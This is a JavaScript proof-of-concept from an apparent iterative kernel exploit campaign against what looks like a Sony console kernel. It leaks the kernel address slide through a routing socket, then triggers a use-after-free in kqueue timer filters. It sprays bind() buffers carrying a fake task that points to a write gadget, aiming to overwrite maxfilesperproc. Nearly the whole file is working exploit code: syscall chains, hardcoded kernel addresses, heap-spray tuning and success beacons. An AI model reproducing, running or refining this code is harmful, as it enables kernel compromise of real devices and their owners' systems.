// probe545 — same carrier as probe544, but the victims are given 1.5 ms to FIRE
// before the delete, and the -12 hold is doubled (16384 nodes ~3.6 ms).
//
// probe544 missed cleanly (blk=1, del=0, post=0). The prime suspect is that the
// 200 us settle is shorter than the Sony timer fire latency, so EV_DELETE calls
// sony_timer_cancel BEFORE the callout fired -> no expiry task is ever enqueued
// -> no stale task -> no write. probe532 only proved the task survives WITHOUT a
// delete; no hardware run has shown a delete'd fired task surviving. Fix: settle
// 1.5 ms so the callout fires+enqueues, while the 3.6 ms hold still covers the
// delete and the bind spray. (The -12 filter wires a 16 KiB range, so N12 is
// capped at 0x4000 idents.)
//
// This is the first test that actually runs the bind(120) carrier from
// research/subagent_evfilt_aio_reclaim.md §4 and subagent_taskq_hold.md §4.2.
// probe517/520 defined B=140/96 but the helper never issued a single bind (it
// only re-armed primers), so the carrier has never executed.
//
// Why this is different from probe531..542 (all count=0):
//   * Those used kevent -15 "primers" as the reclaim carrier. A primer is an
//     EVFILT -15 attach, which rewrites the freed hook with the LEGITIMATE
//     ta_func 0x80472120 and a fresh knote. Even if it reclaimed a victim, the
//     stale task could never call our write thunk. So count=0 did NOT falsify
//     reclaim; it falsified primers.
//   * bind(120) is a 120-byte malloc (class 3 -> zone 128, same as the 0x68
//     hook), non-M_ZERO, and the chunk is freed after copyin without poisoning.
//     It preserves the fake task at +0x48/+0x50/+0x58/+0x60.
//
// Shape (same proven hold as probe542):
//   R0  : maps, /dev/null, /dev/zero, socketpair, kqS/kqP/kqV, route+bind socks
//   R1  : proven RTM slide leak (probe518 form, MSG_DONTWAIT, 50 ms)
//         + fill watch page 0xff + arm sentinel + first -12 bulk + baseline poll
//   R2..: arm 128 -12 nodes/round on kqP (8192 total)
//   R65 : zero watch page -> headBlock acquires the SceFastTaskq hold
//         -> arm 48 past-due EV_DISABLE -15 victims -> settle 200 us
//         -> delete 48 (hooks freed, stale tasks still queued)
//         -> bind(120) x BB (same thread/CPU, payload written)
//         -> sleep 6 ms (hold releases, stale tasks run our thunk)
//         -> poll(pfds,0x401,0)   (-1/EINVAL iff maxfilesperproc == 0x100)
//   R66 : sleep 200 ms -> poll again (late drain)
//   R67 : poll again
//
// Payload in the bind chunk (task at hook+0x48):
//   +0x48 u64 0                 ta_link.next = 0
//   +0x50 u16 0x100             ta_pending -> esi for write32
//   +0x58 u64 THUNK+slide       -> 0xffffffff80e30f60 mov [rdi],esi; ret
//   +0x60 u64 MAXF+slide        ta_context -> maxfilesperproc
//
// Oracle: poll(0x401) baseline 0/0; a hit writes maxfilesperproc=0x100 so
//         poll(0x401) -> -1/EINVAL (22).
const SYS = {
  mmap: 477, open: 5, read: 3, write: 4, socketpair: 135, socket: 97,
  setsockopt: 105, recvfrom: 29, nanosleep: 240, kqueue: 362, kevent: 363,
  poll: 209, bind: 104, close: 6,
};
const N12 = 0x4000;             // 16384 -12 nodes (~3.6 ms; 16 KiB wire limit)
const CHUNK = 128;              // per arming round
const NCHUNK = N12 / CHUNK;     // 64
const KV = 48;                  // victims
const BB = 32;                  // bind spray per round (ROP budget: 41 calls = 740 qwords)
const SA_LEN = 120;
const BIG = 0x401;
const LOW = [0x10000000, 0x20000000, 0x30000000];
const MAP_FIXED_EXCL = 0x5012;
const F12 = 0x0001fff4;         // EV_ADD | filter -12
const F15V = 0x0019fff1;        // EV_ADD|EV_ONESHOT|EV_DISABLE | -15
const F15D = 0x0002fff1;        // EV_DELETE | -15
const THUNK0 = 0xffffffff80472868n;
const MAXF0 = 0xffffffff83b60428n;
const SCG = 0xffffffff83b5c310n, RET180 = 0xffffffff80d08650n;

let headCh = 0, bulkCh = 0, vicCh = 0, delCh = 0, rtmMsg = 0, opt = 0;
let sleep50 = 0, pfds = 0, sa = 0, ff = 0, sv = 0, ev = 0, evbuf = 0;
let zp = 0, np = 0, ts = 0, tsPast = 0, tsZero = 0, sleep800 = 0, sleep6 = 0, sleep200 = 0;
let P = -1, zeroFd = -1, svR = -1, svW = -1, rtmFd = -1, bsock = -1;
let kqS = -1, kqP = -1, kqV = -1;
let slide = 0n, leakOk = 0;
let basePoll = -2, baseEr = -1;
let zeroRet = -2, blk = -2, armVic = -2, delRet = -2, bindSum = -2;
let afterHold = -2, postPoll = -2, postEr = -1;
let late1 = -2, late1e = -1, late2 = -2, late2e = -1;

function fill12(base, count, ident0) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, F12); write32(b + 0xc, 1);
    write64(b + 0x10, 0n); write64(b + 0x18, 0n);
  }
}
function fillVic() {
  for (let i = 0; i < KV; i++) {
    const b = vicCh + i * 0x20;
    write64(b, BigInt(0x7000 + i));
    write32(b + 8, F15V); write32(b + 0xc, 0);
    write64(b + 0x10, BigInt(tsPast)); write64(b + 0x18, 0n);
  }
}
function fillDel() {
  for (let i = 0; i < KV; i++) {
    const b = delCh + i * 0x20;
    write64(b, BigInt(0x7000 + i));
    write32(b + 8, F15D); write32(b + 0xc, 0);
    write64(b + 0x10, 0n); write64(b + 0x18, 0n);
  }
}
function buildPfds() {
  for (let i = 0; i < BIG; i++) { write32(pfds + i * 8, 0xffffffff); write32(pfds + i * 8 + 4, 0); }
}
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(rtmMsg + i, 0);
  write16(rtmMsg + 0, 0x1f0); write8(rtmMsg + 2, 5); write8(rtmMsg + 3, 4);
  write32(rtmMsg + 12, 0x41); write32(rtmMsg + 20, 0x1234);
  write8(rtmMsg + 0x98, 0x58); write8(rtmMsg + 0x99, 2);
  write32(rtmMsg + 0x9c, 0x0100007f);
  write8(rtmMsg + 0xf0, 0xff); write8(rtmMsg + 0xf1, 28);
}
function buildSa() {
  for (let i = 0; i < SA_LEN; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, 2); write8(sa + 3, 80);
  write8(sa + 4, 192); write8(sa + 5, 0); write8(sa + 6, 2); write8(sa + 7, 1);
  write64(sa + 0x48, 0n);
  write16(sa + 0x50, 0x100);
  write64(sa + 0x58, THUNK0 + slide);
  write64(sa + 0x60, MAXF0 + slide);
}
function poc_prepare() {
  headCh = malloc(0x20);
  bulkCh = malloc(CHUNK * 0x20);
  vicCh = malloc(KV * 0x20);
  delCh = malloc(KV * 0x20);
  rtmMsg = malloc(0x1400);
  opt = malloc(16); write32(opt, 5);
  sleep50 = malloc(16); write64(sleep50, 0n); write64(sleep50 + 8, 50000000n);
  pfds = malloc(BIG * 8);
  sa = malloc(SA_LEN);
  ff = malloc(0x1000);
  sv = malloc(8); ev = malloc(0x40); evbuf = malloc(KV * 0x20);
  ts = malloc(16); write64(ts, 2n); write64(ts + 8, 0n);
  tsPast = malloc(16); write64(tsPast, 0xffffffffffffffffn); write64(tsPast + 8, 0n);
  tsZero = malloc(16); write64(tsZero, 0n); write64(tsZero + 8, 0n);
  sleep800 = malloc(16); write64(sleep800, 0n); write64(sleep800 + 8, 1500000n); // 1.5 ms: let the -15 callout fire+enqueue before delete
  sleep6 = malloc(16); write64(sleep6, 0n); write64(sleep6 + 8, 8000000n);
  sleep200 = malloc(16); write64(sleep200, 0n); write64(sleep200 + 8, 200000000n);
  for (let i = 0; i < 0x1000; i++) write8(ff + i, 0xff);
  const z = '/dev/zero'; zp = malloc(z.length + 1);
  for (let i = 0; i < z.length; i++) write8(zp + i, z.charCodeAt(i));
  write8(zp + z.length, 0);
  const n = '/dev/null'; np = malloc(n.length + 1);
  for (let i = 0; i < n.length; i++) write8(np + i, n.charCodeAt(i));
  write8(np + n.length, 0);
  globalThis.POC_ROUNDS = NCHUNK + 4;   // 0..131: final at 129, late polls 130/131
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const call = (rax, args, tag) => ({ rax, address: t.syscall_wrapper, args, tag });
  if (R === 0) return [
    call(SYS.mmap, [LOW[0], 0x10000, 3, MAP_FIXED_EXCL, -1, 0], 'mapP0'),
    call(SYS.mmap, [LOW[1], 0x10000, 3, MAP_FIXED_EXCL, -1, 0], 'mapP1'),
    call(SYS.mmap, [LOW[2], 0x10000, 3, MAP_FIXED_EXCL, -1, 0], 'mapP2'),
    call(SYS.open, [np, 0, 0], 'null'),
    call(SYS.open, [zp, 0, 0], 'zero'),
    call(SYS.socketpair, [1, 1, 0, sv], 'sp'),
    call(SYS.kqueue, [], 'kqS'),
    call(SYS.kqueue, [], 'kqP'),
    call(SYS.kqueue, [], 'kqV'),
    call(SYS.socket, [17, 3, 0], 'rtm'),
    call(SYS.socket, [2, 2, 0], 'bsock'),
    ER,
  ];
  if (R === 1) {
    if (P < 0) return [ER];
    writeRtmMsg();
    fill12(headCh, 1, P);
    fill12(bulkCh, CHUNK, P);
    buildPfds();
    return [
      call(SYS.setsockopt, [rtmFd, 0xffff, 0x20, opt, 16], 'rtmsopt'),
      call(SYS.write, [rtmFd, rtmMsg, 0x1f0], 'rtmwrite'),
      ER,
      call(SYS.nanosleep, [sleep50, 0], 'rtmsleep'),
      call(SYS.recvfrom, [rtmFd, rtmMsg + 0x400, 0x1000, 0x80, 0, 0], 'rtmrecv'),
      ER,
      call(SYS.close, [rtmFd], 'rtmclose'),
      call(SYS.write, [svW, ff, 0x1000], 'fillW0'),
      call(SYS.read, [svR, P + 0x0, 0x1000], 'fillR0'),
      call(SYS.write, [svW, ff, 0x1000], 'fillW1'),
      call(SYS.read, [svR, P + 0x1000, 0x1000], 'fillR1'),
      call(SYS.write, [svW, ff, 0x1000], 'fillW2'),
      call(SYS.read, [svR, P + 0x2000, 0x1000], 'fillR2'),
      call(SYS.write, [svW, ff, 0x1000], 'fillW3'),
      call(SYS.read, [svR, P + 0x3000, 0x1000], 'fillR3'),
      call(SYS.kevent, [kqS, headCh, 1, 0, 0, 0], 'armHead'),
      call(SYS.kevent, [kqP, bulkCh, CHUNK, 0, 0, 0], 'arm0'),
      call(SYS.poll, [pfds, BIG, 0], 'basePoll'),
      ER,
    ];
  }
  if (R >= 2 && R <= NCHUNK) {
    const c = R - 1;
    fill12(bulkCh, CHUNK, P + c * CHUNK);
    return [call(SYS.kevent, [kqP, bulkCh, CHUNK, 0, 0, 0], 'arm' + c), ER];
  }
  if (R === NCHUNK + 1) {
    if (!leakOk) return [ER];      // never call an unslid thunk
    buildSa(); fillVic(); fillDel();
    const calls = [
      call(SYS.read, [zeroFd, P, N12], 'zeroPage'),
      call(SYS.kevent, [kqS, 0, 0, ev, 1, ts], 'headBlock'),
      call(SYS.kevent, [kqV, vicCh, KV, 0, 0, 0], 'armVic'),
      call(SYS.nanosleep, [sleep800, 0], 'settle'),
      call(SYS.kevent, [kqV, delCh, KV, 0, 0, 0], 'delete'),
    ];
    for (let i = 0; i < BB; i++) calls.push(call(SYS.bind, [bsock, sa, SA_LEN], 'bind' + i));
    calls.push(call(SYS.nanosleep, [sleep6, 0], 'afterHold'));
    calls.push(call(SYS.poll, [pfds, BIG, 0], 'postPoll'));
    calls.push(ER);
    return calls;
  }
  if (R === NCHUNK + 2) return [
    call(SYS.nanosleep, [sleep200, 0], 'sleep200'),
    call(SYS.poll, [pfds, BIG, 0], 'late1'),
    ER,
  ];
  return [call(SYS.poll, [pfds, BIG, 0], 'late2'), ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => {
    try {
      const x = BigInt.asUintN(64, p);
      if (x < 0x800000000n || x >= 0x900000000n) return -1;
      return read_uint32(read_memory(Number(x), 4, 'e'), 0);
    } catch (e) { return -1; }
  };
  if (R === 0) {
    P = -1;
    for (let i = 0; i < 3; i++) if (num(v[1 + i]) === LOW[i]) { P = LOW[i]; break; }
    zeroFd = num(v[5]);
    svR = -1; svW = -1; try { svR = read_uint32(read_memory(sv, 4, 'r'), 0); svW = read_uint32(read_memory(sv + 4, 4, 'r'), 0); } catch (e) {}
    kqS = num(v[7]); kqP = num(v[8]); kqV = num(v[9]); rtmFd = num(v[10]); bsock = num(v[11]);
    beacon('P545R', `P=${P}|zero=${zeroFd}|sp=${svR},${svW}|kq=${kqS},${kqP},${kqV}|rtm=${rtmFd}|bsock=${bsock}`);
    return false;
  }
  if (R === 1) {
    const recv = num(v[5]);
    try {
      const a = BigInt.asUintN(64, read64(rtmMsg + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(rtmMsg + 0x400 + 0x180));
      const s1 = a - SCG, s2 = b - RET180;
      const ok = (x) => x >= 0n && x < 0x80000000n;
      if (ok(s1) && s1 === s2) { slide = s1; leakOk = 1; }
    } catch (e) {}
    basePoll = num(v[14]); baseEr = errnoAt(v[15]);
    beacon('P545L', `recv=${recv}|slide=0x${slide.toString(16)}|ok=${leakOk}|base=${basePoll}/${baseEr}|arm=${num(v[12])},${num(v[13])}`);
    return false;
  }
  if (R >= 2 && R <= NCHUNK - 1) return false;
  if (R === NCHUNK) { beacon('P545B', `armLast=${num(v[1])}|chunks=${NCHUNK}|slide=0x${slide.toString(16)}`); return false; }
  if (R === NCHUNK + 1) {
    if (!leakOk) { beacon('P545NO', `leak=${leakOk}|slide=0x${slide.toString(16)}`); return false; }
    zeroRet = num(v[1]); blk = num(v[2]); armVic = num(v[3]); delRet = num(v[5]);
    let bs = 0; for (let i = 0; i < BB; i++) if (num(v[6 + i]) === 0) bs++;
    bindSum = bs;
    afterHold = num(v[6 + BB]); postPoll = num(v[7 + BB]); postEr = errnoAt(v[8 + BB]);
    beacon('P545A', `zero=${zeroRet}|blk=${blk}|vic=${armVic}|del=${delRet}|bindOk=${bindSum}/${BB}|post=${postPoll}/${postEr}|slide=0x${slide.toString(16)}`);
    return false;
  }
  if (R === NCHUNK + 2) {
    late1 = num(v[2]); late1e = errnoAt(v[3]);
    beacon('P545P1', `late1=${late1}/${late1e}`);
    return false;
  }
  late2 = num(v[1]); late2e = errnoAt(v[2]);
  beacon('P545', `base=${basePoll}/${baseEr}|post=${postPoll}/${postEr}|late1=${late1}/${late1e}|late2=${late2}/${late2e}|slide=0x${slide.toString(16)}`);
  return false;
}
function poc_finish() {}
